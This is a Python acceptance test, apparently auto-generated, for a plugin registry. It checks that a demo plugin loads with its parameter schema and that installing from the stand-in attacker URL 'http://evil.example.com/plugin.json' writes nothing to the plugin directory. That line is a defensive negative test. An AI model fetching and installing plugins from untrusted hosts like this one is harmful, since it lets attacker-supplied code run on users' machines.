"""新功能验收断言：插件注册表 + GitHub 一键接入

无插件机制，扩展成本高、风险大；用户明确诉求

由自主立项自动生成，回归会自动加载它。
出问题时直接删掉这个文件即可，不影响其他用例。
"""
import os as _os, sys as _sys
_B = _os.path.dirname(_os.path.dirname(_os.path.abspath(__file__)))
_sys.path.insert(0, _B)
_sys.path.insert(0, _os.path.dirname(_B))

def run():
    import json, os, tempfile, sys
    sys.path.insert(0, 'backend')
    import plugin_registry as pr
    tmp = tempfile.mkdtemp()
    plug = os.path.join(tmp, 'demo')
    os.makedirs(plug)
    with open(os.path.join(plug, 'plugin.json'), 'w') as f:
        json.dump({'name': 'demo', 'description': 'd', 'params': {'x': 'int'}}, f)
    with open(os.path.join(plug, 'run.py'), 'w') as f:
        f.write('def run(x):\n    return x\n')
    reg = pr.PluginRegistry(plugin_dirs=[tmp])
    tools = reg.load_all()
    assert isinstance(tools, dict), 'load_all 应返回 dict'
    assert 'demo' in tools, '插件 demo 未注册'
    assert tools['demo'].get('params') == {'x': 'int'}, '参数 schema 未保留'
    before = set(os.listdir(tmp))
    try:
        reg.install_from_url('http://evil.example.com/plugin.json')
    except Exception:
        pass
    after = set(os.listdir(tmp))
    assert before == after, '非法 URL 不应写入插件目录'
    print('OK')
